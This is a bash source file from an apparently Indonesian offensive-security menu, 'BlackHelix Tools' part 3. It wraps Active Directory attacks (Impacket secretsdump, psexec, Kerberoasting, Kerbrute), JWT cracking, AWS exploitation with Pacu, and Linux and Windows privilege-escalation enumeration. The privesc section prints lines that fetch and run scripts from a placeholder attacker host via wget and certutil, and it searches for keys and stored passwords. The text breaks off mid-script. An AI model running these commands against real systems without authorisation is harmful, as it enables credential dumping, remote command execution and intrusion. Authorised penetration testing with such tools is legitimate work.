#!/bin/bash
# BlackHelix Tools — HACKER MENU PART 3 (Categories 17-22 + extras)
# Author: ARIF
#  Active Directory, Cloud, API, Privesc, Container, Evasion

source "$BH_DIR/core/utils.sh"
source "$BH_DIR/core/installer.sh"

# ══════════════════════════════════════════════════════════════
# CAT 17: ACTIVE DIRECTORY — AD Attacks
# ══════════════════════════════════════════════════════════════
show_hacker_cat17() {
    while true; do
        banner
        header " CAT 17 — ACTIVE DIRECTORY (8 tools)"
        echo ""
        echo -e "${RED}  1)${NC} BloodHound        — AD reconnaissance & graph analysis"
        echo -e "${RED}  2)${NC} CrackMapExec       — AD network service scanner"
        echo -e "${RED}  3)${NC} Impacket Toolkit   — AD protocol attacks (SMB/WMI/Kerberos)"
        echo -e "${RED}  4)${NC} Kerbrute           — Kerberos user enumeration & brute"
        echo -e "${RED}  5)${NC} AD Enumeration     — LDAP domain dump & enumeration"
        echo -e "${RED}  6)${NC} ZeroLogon Check    — CVE-2020-1472 checker"
        echo -e "${RED}  7)${NC} NoPac Check        — CVE-2021-42287/42278 checker"
        echo -e "${RED}  8)${NC} SMB Enumeration    — SMB share, user, and vuln scan"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1)
                install_if_missing "bloodhound" 2>/dev/null || install_if_missing "bloodhound.py" 2>/dev/null
                echo ""
                echo -e "${YELLOW}=== BLOODHOUND ===${NC}"
                echo -e "${GREEN}Jalankan BloodHound GUI:${NC}"
                echo -e "  ${WHITE}bloodhound${NC}"
                echo ""
                echo -e "${YELLOW}Atau BloodHound.py (sharpdump -> neo4j):${NC}"
                echo -ne "${GREEN}[->]${NC} IP Domain Controller: "
                read -r dc_ip
                echo -ne "${GREEN}[->]${NC} Username (DOMAIN\\user): "
                read -r bh_user
                echo -ne "${GREEN}[->]${NC} Password: "
                read -r bh_pass
                [[ -n "$dc_ip" && -n "$bh_user" ]] && {
                    echo -e "${YELLOW}Running BloodHound.py...${NC}"
                    bloodhound-python -d "$(echo "$bh_user" | cut -d'\' -f1)" -u "$(echo "$bh_user" | cut -d'\' -f2)" -p "$bh_pass" -dc "$dc_ip" -c All 2>&1 | tail -20
                    echo -e "${GREEN}Output .json files di directory ini. Import ke BloodHound GUI.${NC}"
                }
                pause
                ;;
            2)
                install_if_missing "crackmapexec" 2>/dev/null
                echo ""
                echo -e "${YELLOW}=== CRACKMAPEXEC ===${NC}"
                echo "  1) SMB scan"
                echo "  2) WINRM scan"
                echo "  3) SSH scan"
                echo "  4) LDAP scan"
                echo ""
                echo -ne "${GREEN}[->]${NC} Pilih: "
                read -r cme_choice
                echo -ne "${GREEN}[->]${NC} Target IP/CIDR: "
                read -r cme_target
                [[ -z "$cme_target" ]] && { warning "Batal"; continue; }
                case $cme_choice in
                    1) crackmapexec smb "$cme_target" 2>&1 | head -30 ;;
                    2) crackmapexec winrm "$cme_target" 2>&1 | head -30 ;;
                    3) crackmapexec ssh "$cme_target" 2>&1 | head -30 ;;
                    4) crackmapexec ldap "$cme_target" 2>&1 | head -30 ;;
                    *) warning "Pilihan gak ada" ;;
                esac
                pause
                ;;
            3)
                install_if_missing "impacket-scripts" 2>/dev/null
                echo ""
                echo -e "${YELLOW}=== IMPACKET TOOLKIT ===${NC}"
                echo "  1) secretsdump — Dump hashes from DC"
                echo "  2) psexec — Remote command via SMB"
                echo "  3) wmiexec — Remote command via WMI"
                echo "  4) smbclient — SMB file access"
                echo "  5) GetUserSPNs — Kerberoast"
                echo "  6) samrdump — SAM enumeration"
                echo ""
                echo -ne "${GREEN}[->]${NC} Pilih: "
                read -r imp_choice
                echo -ne "${GREEN}[->]${NC} Target IP: "
                read -r imp_target
                echo -ne "${GREEN}[->]${NC} Username (DOMAIN\\user): "
                read -r imp_user
                echo -ne "${GREEN}[->]${NC} Password (atau hash NTLM): "
                read -r imp_pass
                [[ -z "$imp_target" ]] && { warning "Batal"; continue; }
                case $imp_choice in
                    1) impacket-secretsdump "$imp_user:$imp_pass@$imp_target" 2>&1 | head -40 ;;
                    2) echo -ne "${GREEN}[->]${NC} Command: "; read -r imp_cmd; [[ -z "$imp_cmd" ]] && imp_cmd="whoami"; impacket-psexec "$imp_user:$imp_pass@$imp_target" "$imp_cmd" 2>&1 | head -30 ;;
                    3) echo -ne "${GREEN}[->]${NC} Command: "; read -r imp_cmd; [[ -z "$imp_cmd" ]] && imp_cmd="whoami"; impacket-wmiexec "$imp_user:$imp_pass@$imp_target" "$imp_cmd" 2>&1 | head -30 ;;
                    4) impacket-smbclient "$imp_user:$imp_pass@$imp_target" 2>&1 | head -20 ;;
                    5) impacket-GetUserSPNs "$imp_user:$imp_pass@$imp_target" -request 2>&1 | head -30 ;;
                    6) impacket-samrdump "$imp_user:$imp_pass@$imp_target" 2>&1 | head -30 ;;
                    *) warning "Pilihan gak ada" ;;
                esac
                pause
                ;;
            4)
                install_if_missing "kerbrute" 2>/dev/null
                echo ""
                echo -e "${YELLOW}=== KERBRUTE ===${NC}"
                echo -ne "${GREEN}[->]${NC} Domain: "
                read -r krb_domain
                echo -ne "${GREEN}[->]${NC} Wordlist user (default: $BH_DIR/wordlists/usernames/common.txt): "
                read -r krb_wordlist
                [[ -z "$krb_domain" ]] && { warning "Batal"; continue; }
                [[ -z "$krb_wordlist" ]] && krb_wordlist="$BH_DIR/wordlists/usernames/common.txt"
                kerbrute userenum -d "$krb_domain" "$krb_wordlist" 2>&1 | head -30
                pause
                ;;
            5)
                echo ""
                echo -e "${YELLOW}=== AD ENUMERATION ===${NC}"
                echo -ne "${GREEN}[->]${NC} Domain Controller IP: "
                read -r enum_dc
                echo -ne "${GREEN}[->]${NC} Domain: "
                read -r enum_dom
                echo -ne "${GREEN}[->]${NC} Username: "
                read -r enum_user
                echo -ne "${GREEN}[->]${NC} Password: "
                read -r enum_pass
                [[ -z "$enum_dc" ]] && { warning "Batal"; continue; }
                ldapsearch -x -H "ldap://$enum_dc" -D "$enum_user@$enum_dom" -w "$enum_pass" -b "DC=$enum_dom,DC=$(echo $enum_dom | cut -d. -f2)" 2>&1 | head -50
                pause
                ;;
            6)
                echo ""
                echo -e "${YELLOW}=== ZEROLOGON CHECK (CVE-2020-1472) ===${NC}"
                echo -ne "${GREEN}[->]${NC} Domain Controller IP: "
                read -r zl_target
                [[ -z "$zl_target" ]] && { warning "Batal"; continue; }
                install_if_missing "python3-pip" 2>/dev/null
                sudo pip3 install zerologon-scanner 2>/dev/null
                python3 -c "from zerologon_scanner import scan; scan('$zl_target')" 2>&1 || {
                    echo -e "${YELLOW}Manual check via impacket:${NC}"
                    impacket-rpcdump "$zl_target" 2>&1 | grep -i "zerologon\|netlogon\|CVE-2020" || echo -e "${RED}[-] Not vulnerable or not reachable${NC}"
                }
                pause
                ;;
            7)
                echo ""
                echo -e "${YELLOW}=== NOPAC CHECK (CVE-2021-42287/42278) ===${NC}"
                echo -ne "${GREEN}[->]${NC} Domain Controller IP: "
                read -r np_target
                echo -ne "${GREEN}[->]${NC} Domain: "
                read -r np_domain
                echo -ne "${GREEN}[->]${NC} Username: "
                read -r np_user
                echo -ne "${GREEN}[->]${NC} Password: "
                read -r np_pass
                [[ -z "$np_target" ]] && { warning "Batal"; continue; }
                install_if_missing "impacket-scripts" 2>/dev/null
                python3 -c "
import sys
sys.path.append('/usr/share/impacket')
from impacket.examples import npcheck
try:
    npcheck.check('$np_domain/$np_user:$np_pass@$np_target')
except Exception as e:
    print(f'Error: {e}')
    print('Manual: https://github.com/cube0x0/NoPac')
" 2>&1 || echo -e "${YELLOW}Install manual: git clone https://github.com/cube0x0/NoPac${NC}"
                pause
                ;;
            8)
                echo ""
                echo -e "${YELLOW}=== SMB ENUMERATION ===${NC}"
                echo -ne "${GREEN}[->]${NC} Target IP: "
                read -r smb_target
                [[ -z "$smb_target" ]] && { warning "Batal"; continue; }
                echo -e "${YELLOW}1) SMB shares${NC}"
                smbclient -L "//$smb_target" -N 2>&1 | head -20
                echo ""
                echo -e "${YELLOW}2) SMB vuln scan${NC}"
                nmap -p445 --script smb-vuln-* -oN "$BH_DIR/output/smb_vuln_$smb_target.txt" "$smb_target" 2>&1 | tail -10
                echo -e "${GREEN}Detail: $BH_DIR/output/smb_vuln_$smb_target.txt${NC}"
                echo ""
                echo -e "${YELLOW}3) SMB users (enum4linux)${NC}"
                enum4linux -U "$smb_target" 2>&1 | grep "user:" | head -20
                pause
                ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

# ══════════════════════════════════════════════════════════════
# CAT 18: CLOUD SECURITY — Cloud Pentesting
# ══════════════════════════════════════════════════════════════
show_hacker_cat18() {
    while true; do
        banner
        header " CAT 18 — CLOUD SECURITY (6 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Pacu (AWS)         — AWS exploitation framework"
        echo -e "${RED}  2)${NC} ScoutSuite         — Multi-cloud security audit"
        echo -e "${RED}  3)${NC} CloudSploit        — Cloud misconfiguration scanner"
        echo -e "${RED}  4)${NC} AWS CLI Recon      — Manual AWS enumeration"
        echo -e "${RED}  5)${NC} Azure AD Enum      — Azure AD & tenant reconnaissance"
        echo -e "${RED}  6)${NC} GCP Enumeration    — GCP resource discovery"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1)
                install_if_missing "pacu" 2>/dev/null
                echo ""
                echo -e "${YELLOW}=== PACU — AWS Exploitation Framework ===${NC}"
                echo -ne "${GREEN}[->]${NC} AWS Access Key ID: "
                read -r aws_key
                echo -ne "${GREEN}[->]${NC} AWS Secret Key: "
                read -r aws_secret
                echo -ne "${GREEN}[->]${NC} AWS Region (default: us-east-1): "
                read -r aws_region
                [[ -z "$aws_region" ]] && aws_region="us-east-1"
                if [[ -n "$aws_key" && -n "$aws_secret" ]]; then
                    export AWS_ACCESS_KEY_ID="$aws_key"
                    export AWS_SECRET_ACCESS_KEY="$aws_secret"
                    export AWS_DEFAULT_REGION="$aws_region"
                    echo -e "${YELLOW}Menjalankan Pacu...${NC}"
                    pacu 2>&1 | head -20
                else
                    echo -e "${YELLOW}Set env variables dulu:${NC}"
                    echo "  export AWS_ACCESS_KEY_ID=your_key"
                    echo "  export AWS_SECRET_ACCESS_KEY=your_secret"
                    echo "  pacu"
                fi
                pause
                ;;
            2)
                install_if_missing "scoutsuite" 2>/dev/null
                echo ""
                echo -e "${YELLOW}=== SCOUTSUITE — Multi-Cloud Security Audit ===${NC}"
                echo "  1) AWS audit"
                echo "  2) Azure audit"
                echo "  3) GCP audit"
                echo ""
                echo -ne "${GREEN}[->]${NC} Pilih cloud provider: "
                read -r ss_choice
                case $ss_choice in
                    1) scout aws --report-dir "$BH_DIR/output/scoutsuite-aws" 2>&1 | tail -10 && echo -e "${GREEN}Report: $BH_DIR/output/scoutsuite-aws${NC}" ;;
                    2) scout azure --report-dir "$BH_DIR/output/scoutsuite-azure" 2>&1 | tail -10 && echo -e "${GREEN}Report: $BH_DIR/output/scoutsuite-azure${NC}" ;;
                    3) scout gcp --report-dir "$BH_DIR/output/scoutsuite-gcp" 2>&1 | tail -10 && echo -e "${GREEN}Report: $BH_DIR/output/scoutsuite-gcp${NC}" ;;
                    *) warning "Pilihan gak ada" ;;
                esac
                pause
                ;;
            3)
                echo ""
                echo -e "${YELLOW}=== CLOUDSPLOIT — Misconfiguration Scanner ===${NC}"
                echo -ne "${GREEN}[->]${NC} AWS Access Key ID: "
                read -r cs_key
                echo -ne "${GREEN}[->]${NC} AWS Secret Key: "
                read -r cs_secret
                [[ -z "$cs_key" || -z "$cs_secret" ]] && { warning "Batal"; continue; }
                sudo npm install -g cloudSploit 2>/dev/null
                cloudSploit --access-key "$cs_key" --secret-key "$cs_secret" 2>&1 | head -40
                pause
                ;;
            4)
                echo ""
                echo -e "${YELLOW}=== AWS CLI RECON ===${NC}"
                echo -e "${YELLOW}Pastikan AWS CLI sudah configure:${NC}"
                echo "  aws configure"
                echo ""
                echo "  1) List S3 buckets"
                echo "  2) List EC2 instances"
                echo "  3) List IAM users"
                echo "  4) List Lambda functions"
                echo "  5) Check public S3 buckets"
                echo ""
                echo -ne "${GREEN}[->]${NC} Pilih: "
                read -r aws_act
                case $aws_act in
                    1) aws s3 ls 2>&1 ;;
                    2) aws ec2 describe-instances --query 'Reservations[*].Instances[*].[InstanceId,State.Name,InstanceType,PublicIpAddress]' --output table 2>&1 ;;
                    3) aws iam list-users 2>&1 | head -30 ;;
                    4) aws lambda list-functions 2>&1 | head -20 ;;
                    5) aws s3 ls 2>&1 | while read -r bucket; do echo "$bucket" | awk '{print $3}' | while read -r b; do aws s3api get-bucket-acl --bucket "$b" 2>/dev/null | grep -i "AllUsers\|AuthenticatedUsers" && echo -e "${RED}[PUBLIC] $b${NC}"; done; done ;;
                    *) warning "Pilihan gak ada" ;;
                esac
                pause
                ;;
            5)
                echo ""
                echo -e "${YELLOW}=== AZURE AD ENUMERATION ===${NC}"
                echo -ne "${GREEN}[->]${NC} Tenant ID atau Domain: "
                read -r az_tenant
                [[ -z "$az_tenant" ]] && { warning "Batal"; continue; }
                echo -e "${YELLOW}1) Check tenant info${NC}"
                curl -s "https://login.microsoftonline.com/$az_tenant/.well-known/openid-configuration" 2>/dev/null | python3 -m json.tool 2>/dev/null | head -20
                echo ""
                echo -e "${YELLOW}2) Check if tenant exists${NC}"
                curl -s "https://login.microsoftonline.com/$az_tenant/.well-known/openid-configuration" 2>/dev/null | grep -q "token_endpoint" && echo -e "${GREEN}[+] Tenant exists!${NC}" || echo -e "${RED}[-] Invalid tenant${NC}"
                echo ""
                echo -e "${YELLOW}Azure AD enumeration tools:${NC}"
                echo "  AzureAD Module: Install-Module -Name AzureAD"
                echo "  ROADtools: sudo pip3 install roadrecon"
                echo "  MicroBurst: https://github.com/NetSPI/MicroBurst"
                pause
                ;;
            6)
                echo ""
                echo -e "${YELLOW}=== GCP ENUMERATION ===${NC}"
                echo -e "${YELLOW}Pastikan gcloud CLI sudah login:${NC}"
                echo "  gcloud auth login"
                echo ""
                echo "  1) List projects"
                echo "  2) List compute instances"
                echo "  3) List storage buckets"
                echo "  4) List IAM policies"
                echo ""
                echo -ne "${GREEN}[->]${NC} Pilih: "
                read -r gcp_act
                case $gcp_act in
                    1) gcloud projects list 2>&1 ;;
                    2) gcloud compute instances list 2>&1 ;;
                    3) gsutil ls 2>&1 ;;
                    4) gcloud projects get-iam-policy $(gcloud config get-value project 2>/dev/null) 2>&1 | head -30 ;;
                    *) warning "Pilihan gak ada" ;;
                esac
                pause
                ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

# ══════════════════════════════════════════════════════════════
# CAT 19: API TESTING — API Security Testing
# ══════════════════════════════════════════════════════════════
show_hacker_cat19() {
    while true; do
        banner
        header " CAT 19 — API TESTING (6 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Arjun             — HTTP parameter discovery"
        echo -e "${RED}  2)${NC} Kiterunner         — API route bruteforce"
        echo -e "${RED}  3)${NC} JWT_Tool           — JSON Web Token attack toolkit"
        echo -e "${RED}  4)${NC} GraphQL Map        — GraphQL introspection & query"
        echo -e "${RED}  5)${NC} Postman/Newman     — API collection runner"
        echo -e "${RED}  6)${NC} Auto API Scan      — Full API security scan pipeline"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1)
                install_if_missing "arjun" 2>/dev/null
                echo ""
                echo -e "${YELLOW}=== ARJUN — Parameter Discovery ===${NC}"
                echo -ne "${GREEN}[->]${NC} URL target: "
                read -r arjun_url
                [[ -z "$arjun_url" ]] && { warning "Batal"; continue; }
                arjun -u "$arjun_url" --output "$BH_DIR/output/arjun_params.txt" 2>&1 | tail -20
                echo -e "${GREEN}Output: $BH_DIR/output/arjun_params.txt${NC}"
                pause
                ;;
            2)
                install_if_missing "kiterunner" 2>/dev/null
                echo ""
                echo -e "${YELLOW}=== KITERUNNER — API Route Bruteforce ===${NC}"
                echo -ne "${GREEN}[->]${NC} URL target (ex: https://target.com/api/): "
                read -r kr_url
                echo -ne "${GREEN}[->]${NC} Wordlist (default: $BH_DIR/wordlists/directories/common.txt): "
                read -r kr_wordlist
                [[ -z "$kr_url" ]] && { warning "Batal"; continue; }
                [[ -z "$kr_wordlist" ]] && kr_wordlist="$BH_DIR/wordlists/directories/common.txt"
                kiterunner brute --url "$kr_url" --wordlist "$kr_wordlist" 2>&1 | head -40
                pause
                ;;
            3)
                install_if_missing "jwt_tool" 2>/dev/null
                echo ""
                echo -e "${YELLOW}=== JWT TOOL — JSON Web Token Attacks ===${NC}"
                echo "  1) Decode JWT"
                echo "  2) Crack JWT secret"
                echo "  3) JWT algorithm confusion (none algo)"
                echo "  4) JWT kid injection"
                echo ""
                echo -ne "${GREEN}[->]${NC} Pilih: "
                read -r jwt_act
                echo -ne "${GREEN}[->]${NC} JWT token: "
                read -r jwt_token
                [[ -z "$jwt_token" ]] && { warning "Batal"; continue; }
                case $jwt_act in
                    1) jwt_tool "$jwt_token" -T 2>&1 | head -30 ;;
                    2) jwt_tool "$jwt_token" -C -d "$BH_DIR/wordlists/passwords/common.txt" 2>&1 | head -20 ;;
                    3) jwt_tool "$jwt_token" -X a 2>&1 | head -20 ;;
                    4) jwt_tool "$jwt_token" -X k 2>&1 | head -20 ;;
                    *) warning "Pilihan gak ada" ;;
                esac
                pause
                ;;
            4)
                echo ""
                echo -e "${YELLOW}=== GRAPHQL MAP ===${NC}"
                echo -ne "${GREEN}[->]${NC} URL GraphQL endpoint: "
                read -r gql_url
                [[ -z "$gql_url" ]] && { warning "Batal"; continue; }
                install_if_missing "python3-pip" 2>/dev/null
                sudo pip3 install graphql-map 2>/dev/null
                echo -e "${YELLOW}1) Introspection query${NC}"
                curl -s -X POST "$gql_url" -H "Content-Type: application/json" -d '{"query":"{__schema{types{name fields{name}}}}"}' 2>/dev/null | python3 -m json.tool 2>/dev/null | head -40
                echo ""
                echo -e "${YELLOW}2) GraphQL visualizer${NC}"
                echo "  graphql-map -e $gql_url -o $BH_DIR/output/graphql_map.html"
                echo -e "${GREEN}Manual: https://github.com/graphql/graphql-playground${NC}"
                pause
                ;;
            5)
                echo ""
                echo -e "${YELLOW}=== POSTMAN/NEWMAN — API Collection Runner ===${NC}"
                echo -ne "${GREEN}[->]${NC} Path ke Postman collection (.json): "
                read -r pm_coll
                [[ -z "$pm_coll" ]] && { warning "Batal"; continue; }
                [[ ! -f "$pm_coll" ]] && { warning "File not found"; continue; }
                install_if_missing "newman" 2>/dev/null
                newman run "$pm_coll" --reporters cli,json --reporter-json-export "$BH_DIR/output/newman_report.json" 2>&1 | head -50
                echo -e "${GREEN}Report: $BH_DIR/output/newman_report.json${NC}"
                pause
                ;;
            6)
                echo ""
                echo -e "${YELLOW}=== AUTO API SCAN ===${NC}"
                echo -ne "${GREEN}[->]${NC} URL base API (ex: https://target.com/api/): "
                read -r api_url
                [[ -z "$api_url" ]] && { warning "Batal"; continue; }
                echo -e "${YELLOW}Scanning API...${NC}"
                echo ""
                # Phase 1: Parameter discovery
                echo -e "${GREEN}[1/5]${NC} Parameter discovery..."
                install_if_missing "arjun" 2>/dev/null
                arjun -u "$api_url" --output "$BH_DIR/output/api_params.txt" 2>/dev/null
                # Phase 2: Directory busting
                echo -e "${GREEN}[2/5]${NC} Route discovery..."
                install_if_missing "ffuf" 2>/dev/null
                ffuf -u "${api_url}FUZZ" -w "$BH_DIR/wordlists/directories/common.txt" -o "$BH_DIR/output/api_routes.json" 2>/dev/null
                # Phase 3: JWT check
                echo -e "${GREEN}[3/5]${NC} JWT analysis..."
                echo -e "${YELLOW}  Check response headers for JWT...${NC}"
                curl -s -D- "$api_url" 2>/dev/null | grep -i "token\|jwt\|bearer" || echo "  No JWT detected"
                # Phase 4: GraphQL check
                echo -e "${GREEN}[4/5]${NC} GraphQL introspection..."
                gql_check=$(curl -s -X POST "$api_url" -H "Content-Type: application/json" -d '{"query":"{__schema{types{name}}}"}' 2>/dev/null)
                echo "$gql_check" | grep -q "data" && echo -e "  ${RED}[!] GraphQL introspection enabled!${NC}" || echo -e "  ${GREEN}[+] No GraphQL introspection${NC}"
                # Phase 5: Security headers
                echo -e "${GREEN}[5/5]${NC} Security headers check..."
                curl -s -I "$api_url" 2>/dev/null | grep -i "x-frame-options\|x-xss-protection\|content-security-policy\|strict-transport-security" || echo "  Missing security headers"
                echo ""
                echo -e "${GREEN}Scan selesai! Output:${NC}"
                echo "  Parameters: $BH_DIR/output/api_params.txt"
                echo "  Routes: $BH_DIR/output/api_routes.json"
                pause
                ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

# ══════════════════════════════════════════════════════════════
# CAT 20: PRIVESC — Privilege Escalation
# ══════════════════════════════════════════════════════════════
show_hacker_cat20() {
    while true; do
        banner
        header " CAT 20 — PRIVESC (8 tools)"
        echo ""
        echo -e "${RED}  1)${NC} LinPEAS           — Linux privilege escalation (local)"
        echo -e "${RED}  2)${NC} WinPEAS           — Windows privilege escalation (local)"
        echo -e "${RED}  3)${NC} Linux Smart Enum  — Automated Linux privesc enumeration"
        echo -e "${RED}  4)${NC} Windows Smart Enum — Automated Windows privesc enumeration"
        echo -e "${RED}  5)${NC} SUID/Capabilities — Find SUID binaries & capabilities"
        echo -e "${RED}  6)${NC} Kernel Exploit    — Check kernel vuln & suggest exploit"
        echo -e "${RED}  7)${NC} CVE Scanner       — Check system for known CVEs"
        echo -e "${RED}  8)${NC} Auto Privesc      — Full auto privilege escalation pipeline"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1)
                echo ""
                echo -e "${YELLOW}=== LINPEAS — Linux Privesc ===${NC}"
                echo "  1) Download & run LinPEAS from remote"
                echo "  2) Use local LinPEAS (if available)"
                echo "  3) Show LinPEAS commands manual"
                echo ""
                echo -ne "${GREEN}[->]${NC} Pilih: "
                read -r lp_choice
                case $lp_choice in
                    1)
                        echo -e "${YELLOW}Downloading LinPEAS...${NC}"
                        curl -s -L "https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh" -o "$BH_DIR/output/linpeas.sh" 2>/dev/null
                        chmod +x "$BH_DIR/output/linpeas.sh"
                        echo -e "${GREEN}Downloaded! Jalankan:${NC}"
                        echo "  bash $BH_DIR/output/linpeas.sh"
                        echo ""
                        echo -e "${YELLOW}Atau transfer ke target:${NC}"
                        echo "  python3 -m http.server 8080  (dari local)"
                        echo "  wget http://YOUR_IP:8080/linpeas.sh && bash linpeas.sh"
                        ;;
                    2)
                        if [[ -f "$BH_DIR/output/linpeas.sh" ]]; then
                            echo -e "${YELLOW}Running LinPEAS...${NC}"
                            bash "$BH_DIR/output/linpeas.sh" 2>&1 | head -80
                        else
                            warning "LinPEAS belum di-download. Pilih opsi 1 dulu"
                        fi
                        ;;
                    3)
                        echo -e "${YELLOW}LinPEAS manual:${NC}"
                        echo "  curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh"
                        echo "  Atau transfer: scp linpeas.sh user@target:/tmp/"
                        echo "  chmod +x /tmp/linpeas.sh && /tmp/linpeas.sh"
                        ;;
                esac
                pause
                ;;
            2)
                echo ""
                echo -e "${YELLOW}=== WINPEAS — Windows Privesc ===${NC}"
                echo "  1) Download WinPEAS.exe"
                echo "  2) Download WinPEAS.bat"
                echo "  3) Show WinPEAS commands manual"
                echo ""
                echo -ne "${GREEN}[->]${NC} Pilih: "
                read -r wp_choice
                case $wp_choice in
                    1)
                        echo -e "${YELLOW}Downloading WinPEAS.exe...${NC}"
                        curl -s -L "https://github.com/peass-ng/PEASS-ng/releases/latest/download/winpeas.exe" -o "$BH_DIR/output/winpeas.exe" 2>/dev/null
                        echo -e "${GREEN}Downloaded! Transfer ke target:${NC}"
                        echo "  python3 -m http.server 8080"
                        echo "  certutil -urlcache -f http://YOUR_IP:8080/winpeas.exe winpeas.exe"
                        echo "  .\\winpeas.exe"
                        ;;
                    2)
                        echo -e "${YELLOW}Downloading WinPEAS.bat...${NC}"
                        curl -s -L "https://raw.githubusercontent.com/peass-ng/PEASS-ng/master/winPEAS/winPEASbat/winPEAS.bat" -o "$BH_DIR/output/winpeas.bat" 2>/dev/null
                        echo -e "${GREEN}Downloaded!${NC}"
                        ;;
                    3)
                        echo -e "${YELLOW}WinPEAS manual:${NC}"
                        echo "  https://github.com/peass-ng/PEASS-ng/releases"
                        echo "  winpeas.exe output.txt (plain text)"
                        echo "  winpeas.exe > output.txt 2>&1"
                        ;;
                esac
                pause
                ;;
            3)
                echo ""
                echo -e "${YELLOW}=== LINUX SMART ENUM ===${NC}"
                echo -e "${YELLOW}Running Linux privilege escalation enumeration...${NC}"
                echo ""
                echo -e "${GREEN}[1] System info${NC}"
                uname -a
                echo ""
                echo -e "${GREEN}[2] User & groups${NC}"
                id; whoami; cat /etc/passwd 2>/dev/null | grep -v "nologin\|false" | head -10
                echo ""
                echo -e "${GREEN}[3] SUID binaries${NC}"
                find / -perm -4000 2>/dev/null | head -20
                echo ""
                echo -e "${GREEN}[4] Sudo permissions${NC}"
                sudo -l 2>/dev/null | head -20
                echo ""
                echo -e "${GREEN}[5] Cron jobs${NC}"
                ls -la /etc/cron* 2>/dev/null
                cat /etc/crontab 2>/dev/null | head -10
                echo ""
                echo -e "${GREEN}[6] Network connections${NC}"
                ss -tlnp 2>/dev/null | head -15
                echo ""
                echo -e "${GREEN}[7] Interesting files${NC}"
                find / -type f \( -name "*.key" -o -name "*.pem" -o -name "*.ovpn" -o -name "id_rsa" -o -name "*.db" \) 2>/dev/null | head -10
                echo ""
                echo -e "${GREEN}[8] Writable directories in PATH${NC}"
                for dir in $(echo "$PATH" | tr ':' ' '); do
                    [[ -w "$dir" ]] && echo -e "${RED}[Writable] $dir${NC}"
                done
                pause
                ;;
            4)
                echo ""
                echo -e "${YELLOW}=== WINDOWS SMART ENUM ===${NC}"
                echo -e "${YELLOW}Jalankan perintah ini di target Windows:${NC}"
                echo ""
                echo -e "${GREEN}[1] System info${NC}"
                echo '  systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"'
                echo ""
                echo -e "${GREEN}[2] User info${NC}"
                echo '  whoami /all'
                echo '  net users'
                echo '  net localgroup Administrators'
                echo ""
                echo -e "${GREEN}[3] Service permissions${NC}"
                echo '  sc query'
                echo '  wmic service get name,displayname,pathname,startmode | findstr /i "auto"'
                echo ""
                echo -e "${GREEN}[4] Registry auto-login${NC}"
                echo '  reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>nul | findstr "DefaultUserName DefaultPassword"'
                echo ""
                echo -e "${GREEN}[5] Unquoted service paths${NC}"
                echo '  wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows" | findstr /i /v """'
                echo ""
                echo -e "${GREEN}[6] AlwaysInstallElevated${NC}"
                echo '  reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated'
                echo ""
                echo -e "${GREEN}[7] Stored credentials${NC}"
                echo '  cmdkey /list'
                echo '  dir /s *pass* == *.cred == *.txt == *.cfg 2>nul'
                pause
                ;;
            5)
                echo ""
                echo -e "${YELLOW}=== SUID / CAPABILITIES ===${NC}"
                echo -e "${GREEN}[1] SUID binaries${NC}"
                echo "  find / -perm -4000 -type f 2>/dev/null"
                echo ""
                echo -e "${GREEN}[2] SGID binaries${NC}"
                echo "  find / -perm -2000 -type f 2>/dev/null"
                echo ""
                echo -e "${GREEN}[3] Capabilities${NC}"
                echo "  getcap -r / 2>/dev/null"
                echo ""
                echo -e "${GREEN}[4] Check GTFOBins for known SUID exploits${NC}"
                echo "  https://gtfobins.github.io/"
                echo ""
                local suid_list=$(find / -perm -4000 -type f 2>/dev/null | head -20)
                if [[ -n "$suid_list" ]]; then
                    echo -e "${YELLOW}SUID binaries found on this system:${NC}"
                    echo "$suid_list"
                else
                    echo -e "${YELLOW}Run as root to scan SUID on this system${NC}"
                fi
                pause
                ;;
            6)
                echo ""
                echo -e "${YELLOW}=== KERNEL EXPLOIT ===${NC}"
                local kernel=$(uname -r)
                echo -e "  Kernel: ${WHITE}$kernel${NC}"
                echo ""
                echo -e "${YELLOW}Searching known kernel exploits...${NC}"
                install_if_missing "searchsploit" 2>/dev/null
                searchsploit "linux kernel $kernel" 2>/dev/null | grep -i "privilege\|local" | head -10
                echo ""
                echo -e "${YELLOW}Check kernel vuln online:${NC}"
                echo "  https://www.cvedetails.com/product/47/Linux-Linux-Kernel.html"
                pause
                ;;
            7)
                echo ""
                echo -e "${YELLOW}=== CVE SCANNER ===${NC}"
                echo -e "${YELLOW}Scanning system for known CVEs...${NC}"
                echo ""
                echo -e "${GREEN}[1] OS version${NC}"
                cat /etc/os-release 2>/dev/null | head -5
                echo ""
                echo -e "${GREEN}[2] Package version check${NC}"
                if command -v dpkg &>/dev/null; then
                    dpkg -l 2>/dev/null | head -5
                    echo -e "${YELLOW}Total packages: $(dpkg -l 2>/dev/null | wc -l)${NC}"
                elif command -v rpm &>/dev/null; then
                    rpm -qa 2>/dev/null | head -5
